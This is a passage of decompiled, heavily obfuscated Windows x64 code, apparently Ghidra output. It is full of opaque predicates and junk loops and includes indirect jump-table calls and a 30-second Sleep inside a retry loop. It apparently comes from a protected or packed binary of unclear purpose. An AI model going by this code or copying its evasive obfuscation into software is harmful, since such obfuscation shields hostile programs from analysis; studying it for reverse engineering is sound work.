              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13a0) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x139c) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x139c) & 1) != 0);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                   (int)auStack_68 + iVar13 + -0x77c409e1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1398) =
                   ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x58e82bfb) * -0x2e686ce9 >> 0xd & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1398) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x1394) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1394) & 1) != 0);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                   (int)auStack_68 + iVar13 + -0x3de3e853;
              uVar41 = (ulonglong)(bVar25 ^ (bVar26 ^ 0xff) & 1);
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1390) =
                   (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13) + 0xe8cb1fa7 ^ 0x775c10e8) * -0x47858800 >>
                    0x1c & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1390) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x138c) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x138c) & 1) != 0);
              }
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x44cda039;
              uVar27 = uVar14 + 0x813485e7;
              *(bool *)((longlong)auStack_68 + lVar17 + 5000) =
                   (uVar27 + (uVar14 ^ uVar27) * -0x7ecb7a19 >> 0x1b & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 5000) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 +
                           (ulonglong)
                           (uint)((*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x6dc68669) -
                                 (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x6dc68669)) +
                           lVar17 + 0x1384) = uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1384) & 1) != 0);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                   (int)auStack_68 + iVar13 + -0x38472e87;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1380) =
                   ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x75fe4b45) * 0x46cd2287 >> 0x12 & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1380) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x137c) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x137c) & 1) != 0);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                   (int)auStack_68 + iVar13 + 0xa450017;
            }
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1378) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0x7ef2f6e1 ^ 0xd2918d3a) * 0x1bded800 >>
                  0x18 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1378) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1374) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1374) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xacebc9ca;
            uVar27 = uVar14 + 0x79990286;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1370) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x79990287 >> 5 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1370) & 1) == 0) {
              uVar30 = (ulonglong)(((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              uVar14 = 0;
              puVar36 = puVar35;
              do {
                uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x2677bda0;
                uVar46 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x2677bda0;
                uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc7080d5e;
                uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc7080d5e;
                uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb68bd568;
                uVar47 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb68bd568;
                puVar35 = puVar36;
                if (((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                       (int)auStack_68 + 0x14eb + iVar13) + 0x6909b662 ^ 0x238eb2) * 0x52ea38d1 >>
                      0x15 & 1) == 0 &&
                    (uVar37 * 0x608e9780 ^ uVar37 * 0x30c11d2f >> 0xd) !=
                    (uVar46 * 0x608e9780 ^ uVar46 * 0x30c11d2f >> 0xd)) &&
                    ((uVar27 * 0x5a846680 ^ uVar27 * -0x494af733 >> 0xd) !=
                     (uVar42 * 0x5a846680 ^ uVar42 * -0x494af733 >> 0xd) + 1 ||
                    uVar38 + 0xa1c0be68 + (uVar38 ^ uVar38 + 0xa1c0be68) * -0x5e3f4197 !=
                    uVar47 + 0xa1c0be68 + (uVar47 ^ uVar47 + 0xa1c0be68) * -0x5e3f4197)) {
                  *(undefined8 *)(puVar36 + -8) = 0x14007a816;
                  lVar18 = FUN_1400a69b0();
                  lVar18 = -lVar18;
                  puVar28 = (uint *)(puVar36 + lVar18);
                  *(undefined8 *)(puVar36 + lVar18 + -8) = 0x14007a826;
                  lVar19 = FUN_1400a69b0();
                  lVar19 = -lVar19;
                  pdVar32 = (double *)(puVar36 + lVar19 + lVar18);
                  *(undefined8 *)(puVar36 + lVar19 + lVar18 + -8) = 0x14007a836;
                  lVar20 = FUN_1400a69b0();
                  lVar20 = -lVar20;
                  *puVar28 = 0x3a0963a;
                  uVar27 = (*puVar28 ^ 0x2406f6c0) * -0x61c8864f;
                  uVar27 = uVar27 ^ uVar27 >> 7;
                  *pdVar32 = (double)(int)uVar27;
                  *puVar28 = (uint)(longlong)*pdVar32;
                  puVar36[lVar20 + lVar19 + lVar18] = 0x4f;
                  puVar36[lVar20 + lVar19 + lVar18 + 1] = 0x1e;
                  puVar36[lVar20 + lVar19 + lVar18 + 2] = 0x4e;
                  puVar36[lVar20 + lVar19 + lVar18 + 3] = 0x7e;
                  uVar43 = CONCAT44(uVar27,uVar27);
                  *(undefined8 *)(puVar36 + lVar20 + lVar19 + lVar18 + -8) = 0x14007a892;
                  lVar21 = FUN_1400a69b0();
                  puVar35 = puVar36 + -lVar21 + lVar20 + lVar19 + lVar18;
                  *(undefined8 *)(puVar36 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
                }
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x136c) = uVar14 < (uint)uVar30;
                puVar36 = puVar35;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x136c) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                 (int)auStack_68 + iVar13 + -0x6242c021;
            if ((uVar41 & 1) == 0) goto LAB_14007c49d;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x953410c9;
            uVar27 = uVar14 + 0x634026f0;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1368) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x634026f1 >> 1 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1368) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1364) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1364) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                 (int)auStack_68 + iVar13 + -0x24d53fbd;
            uVar43 = *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfd8);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xc5b7acf9;
            uVar27 = uVar14 + 0x49743999;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1360) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x49743999 >> 0x19 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1360) & 1) == 0) {
              uVar41 = (ulonglong)(((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              uVar14 = 0;
              do {
                uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
                uVar42 = (int)auStack_68 + 0x14eb + iVar13;
                uVar38 = uVar27 + (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                                  *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4));
                uVar37 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42) + 0x59f21e56 ^
                         0x6e92019;
                uVar46 = DAT_1400c3820 + (uVar37 * -0x260d8800 | uVar37 * 0x5f1b3e4f >> 0x15);
                bVar26 = (byte)DAT_1400c3820 ^ (byte)uVar42;
                bVar25 = bVar26 & 0x1f;
                bVar26 = bVar26 & 0x1f;
                bVar48 = (ulonglong)
                         (((uVar27 << bVar25 | uVar27 >> 0x20 - bVar25) ^ uVar27 >> 0xd) *
                         -0x69488c0b) % 0xffd ==
                         (ulonglong)
                         (((uVar38 << bVar26 | uVar38 >> 0x20 - bVar26) ^ uVar38 >> 0xd) *
                         -0x2543230f) % 0xffd;
                uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa84b3d37;
                uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa84b3d37;
                uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42;
                if ((uVar42 + 0x89264085 + (uVar42 ^ uVar42 + 0x89264085) & 1) == 0) {
                  bVar48 = bVar48 && (uVar27 * -0x14853080 ^ uVar27 * 0x37d6f59f >> 0xd) ==
                                     (uVar37 * -0x14853080 ^ uVar37 * 0x37d6f59f >> 0xd);
                }
                uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x4adfa3d8U ^ 0xa1df0524
                ;
                uVar37 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x4adfa3d8U ^ 0xa1df0524
                ;
                uVar42 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x6bd4b041U ^ 0x54337046
                ;
                uVar38 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x6bd4b041U ^ 0x54337046
                ;
                puVar36 = puVar35;
                DAT_1400c3820 = uVar46;
                if (!(bool)((bVar48 | (uVar27 * 0x537e800 | uVar27 * -0x14ff5903 >> 0x15) ==
                                      (uVar37 * 0x537e800 | uVar37 * -0x14ff5903 >> 0x15) + 1) &
                           (bVar48 | (uVar42 * 0x3e003800 | uVar42 * 0x3fe7c007 >> 0x15) ==
                                     (uVar38 * 0x3e003800 | uVar38 * 0x3fe7c007 >> 0x15)))) {
                  *(undefined8 *)(puVar35 + -8) = 0x14007ac06;
                  lVar18 = FUN_1400a69b0();
                  lVar18 = -lVar18;
                  puVar28 = (uint *)(puVar35 + lVar18);
                  *(undefined8 *)(puVar35 + lVar18 + -8) = 0x14007ac16;
                  lVar19 = FUN_1400a69b0();
                  lVar19 = -lVar19;
                  pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
                  *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x14007ac26;
                  lVar20 = FUN_1400a69b0();
                  lVar20 = -lVar20;
                  *puVar28 = 0x49732658;
                  uVar27 = (*puVar28 ^ 0xb3adc73b) * -0x61c8864f;
                  uVar27 = uVar27 ^ uVar27 >> 7;
                  *pdVar32 = (double)(int)uVar27;
                  *puVar28 = (uint)(longlong)*pdVar32;
                  puVar35[lVar20 + lVar19 + lVar18] = 0x17;
                  puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x77;
                  puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x7a;
                  puVar35[lVar20 + lVar19 + lVar18 + 3] = 0x13;
                  uVar44 = CONCAT44(uVar27,uVar27);
                  *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x14007ac7f;
                  lVar21 = FUN_1400a69b0();
                  puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
                  *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar44;
                }
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x135c) = uVar14 < (uint)uVar41;
                puVar35 = puVar36;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x135c) & 1) != 0);
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
              uVar42 = (int)auStack_68 + 0x14eb + iVar13;
              uVar38 = uVar14 + (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                                *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4));
              uVar27 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42) + 0x403f0a4f ^
                       0x2d347616;
              uVar37 = DAT_1400c3820 + (uVar27 * 0x5be2c800 | uVar27 * 0x6d0b7c59 >> 0x15);
              bVar26 = (byte)DAT_1400c3820 ^ (byte)uVar42;
              bVar25 = bVar26 & 0x1f;
              bVar26 = bVar26 & 0x1f;
              bVar48 = (ulonglong)
                       (((uVar14 << bVar25 | uVar14 >> 0x20 - bVar25) ^ uVar14 >> 0xd) * -0x428899d)
                       % 0xffd ==
                       (ulonglong)
                       (((uVar38 << bVar26 | uVar38 >> 0x20 - bVar26) ^ uVar38 >> 0xd) * -0x1a1da45f
                       ) % 0xffd;
              uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x9b0cb8dfU ^ 0xa27dad7f;
              uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x9b0cb8dfU ^ 0xa27dad7f;
              if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42 ^ 0x28a60) *
                   -0x5311f745 >> 0x12 & 1) == 0) {
                bVar48 = bVar48 && (uVar14 * -0x7752f800 | uVar14 * 0x397115a1 >> 0x15) ==
                                   (uVar27 * -0x7752f800 | uVar27 * 0x397115a1 >> 0x15);
              }
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa0dc6e50;
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xa0dc6e50;
              uVar42 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xfc507c4eU ^ 0xd535b967;
              uVar38 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xfc507c4eU ^ 0xd535b967;
              DAT_1400c3820 = uVar37;
              if (!(bool)((bVar48 | (uVar14 * -0x1c124f80 ^ uVar14 * 0x49c7db61 >> 0xd) ==
                                    (uVar27 * -0x1c124f80 ^ uVar27 * 0x49c7db61 >> 0xd) + 1) &
                         (bVar48 | (uVar42 * 0x2e294800 | uVar42 * 0x2965c529 >> 0x15) ==
                                   (uVar38 * 0x2e294800 | uVar38 * 0x2965c529 >> 0x15)))) {
                *(undefined8 *)(puVar36 + -8) = 0x14007ae8b;
                lVar18 = FUN_1400a69b0();
                lVar18 = -lVar18;
                puVar28 = (uint *)(puVar36 + lVar18);
                *(undefined8 *)(puVar36 + lVar18 + -8) = 0x14007ae9b;
                lVar19 = FUN_1400a69b0();
                lVar19 = -lVar19;
                pdVar32 = (double *)(puVar36 + lVar19 + lVar18);
                *(undefined8 *)(puVar36 + lVar19 + lVar18 + -8) = 0x14007aeab;
                lVar20 = FUN_1400a69b0();
                lVar20 = -lVar20;
                *puVar28 = 0x23ad6816;
                uVar14 = (*puVar28 ^ 0x8e5dfb36) * -0x61c8864f;
                uVar14 = uVar14 ^ uVar14 >> 7;
                *pdVar32 = (double)(int)uVar14;
                *puVar28 = (uint)(longlong)*pdVar32;
                puVar36[lVar20 + lVar19 + lVar18] = 0x7d;
                puVar36[lVar20 + lVar19 + lVar18 + 1] = 0x13;
                puVar36[lVar20 + lVar19 + lVar18 + 2] = 0x3c;
                puVar36[lVar20 + lVar19 + lVar18 + 3] = 0x1e;
                uVar44 = CONCAT44(uVar14,uVar14);
                *(undefined8 *)(puVar36 + lVar20 + lVar19 + lVar18 + -8) = 0x14007af05;
                lVar21 = FUN_1400a69b0();
                puVar35 = puVar36 + -lVar21 + lVar20 + lVar19 + lVar18;
                *(undefined8 *)(puVar36 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar44;
              }
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xedf21e90;
            uVar27 = uVar14 + 0xb5f73308;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1358) =
                 (uVar27 + (uVar14 ^ uVar27) * -0x4a08ccf7 >> 10 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1358) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1354) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1354) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                 (int)auStack_68 + iVar13 + -0x339806b9;
            uVar44 = *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfe0);
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1350) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0x761894bf ^ 0x973d29a9) * 0x2de8b800 >>
                  0x15 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1350) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x134c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x134c) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x53805bad
            ;
            uVar14 = (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x15c6887f) -
                     (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x15c6887f);
            uVar27 = ((*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) -
                      (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x3a3dbe97)) +
                      0xc5c2416bU & 7) + uVar14 ^ uVar14;
            *(bool *)((longlong)auStack_68 +
                     (ulonglong)
                     (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x3a770467U ^
                     *(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x3a770467U) + lVar17 +
                     0x1348) = uVar14 == 0;
            uVar14 = uVar27 + uVar14;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1348) & 1) != 0) {
              uVar14 = uVar27;
            }
            UNRECOVERED_JUMPTABLE_00 = (code *)(&PTR_LAB_1400a8610)[(int)uVar14];
            *(undefined8 *)(puVar35 + -0x28) = 0x14007b178;
            iVar15 = (*UNRECOVERED_JUMPTABLE_00)(uVar44,uVar43);
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1344) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0x12193e2 ^ 0xb493cb28) * -0x4a4da735 >>
                  0x1b & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1344) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1340) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1340) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x360be4df
            ;
            if (iVar15 != 0) break;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x12e8) =
                 ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x909d33a5) * 0x55182e80 >> 0x15 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12e8) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x12e4) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12e4) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) =
                 (int)auStack_68 + iVar13 + -0x45d734ef;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe88) = Sleep_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe88);
            *(undefined8 *)(puVar35 + -0x28) = 0x14007bffb;
            (*UNRECOVERED_JUMPTABLE_00)(30000);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x46804ce7;
            uVar27 = uVar14 + 0x79622bb0;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x12e0) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x79622bb1 >> 2 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12e0) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x12dc) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12dc) & 1) != 0);
              *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf50) = 0x14007c0e3;
                    /* WARNING: Could not recover jumptable at 0x00014007c0e1. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (**(code **)((longlong)auStack_68 + lVar17 + 0xf50))();
              return;
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xd6487b71;
            uVar27 = uVar14 + 0x13fa97d0;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x12d8) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x13fa97d1 >> 0x1d & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12d8) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x12d4) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12d4) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x3ee17db5
            ;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x35d491fb;
            uVar27 = uVar14 + 0xf6be494f;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x12d0) =
                 (uVar27 + (uVar14 ^ uVar27) * -0x941b6b1 >> 0x19 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12d0) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x12cc) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12cc) & 1) != 0);
            }
            *(bool *)((longlong)auStack_68 + lVar17 + 0x12c8) =
                 ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x7dd0f522) * 0x1a068501 >> 0xe & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12c8) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x12c4) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12c4) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                 (int)auStack_68 + iVar13 + -0x3985f4d5;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x38353b5;
            uVar27 = uVar14 + 0x30fde637;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x12c0) =
                 (uVar27 + (uVar14 ^ uVar27) * 0x30fde637 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12c0) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x12bc) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12bc) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xbf2960f6;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x12b8) =
                 ((uVar14 * -0x3a751e80 ^ uVar14 * -0x4274ea3d >> 0xd) >> 7 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12b8) & 1) == 0) {
              *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xee0) = &LAB_14007c423;
              UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xee0);
                    /* WARNING: Could not recover jumptable at 0x00014007c420. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (*UNRECOVERED_JUMPTABLE_00)
                        (((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1,0,UNRECOVERED_JUMPTABLE_00);
              return;
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x4cfc421;
            *(int *)((longlong)auStack_68 + lVar17 + 0xff0) =
                 *(int *)((longlong)auStack_68 + lVar17 + 0xff0) + 1;
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x8a4489ad;
          uVar27 = uVar14 + 0x2f26889e;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x133c) =
               (uVar27 + (uVar14 ^ uVar27) * 0x2f26889f & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x133c) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1338) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1338) & 1) != 0);
          }
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1334) =
               (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13) + 0xdd651ffb ^ 0xe2964646) * 0x3ff359bd >> 0x15
               & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1334) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1330) =
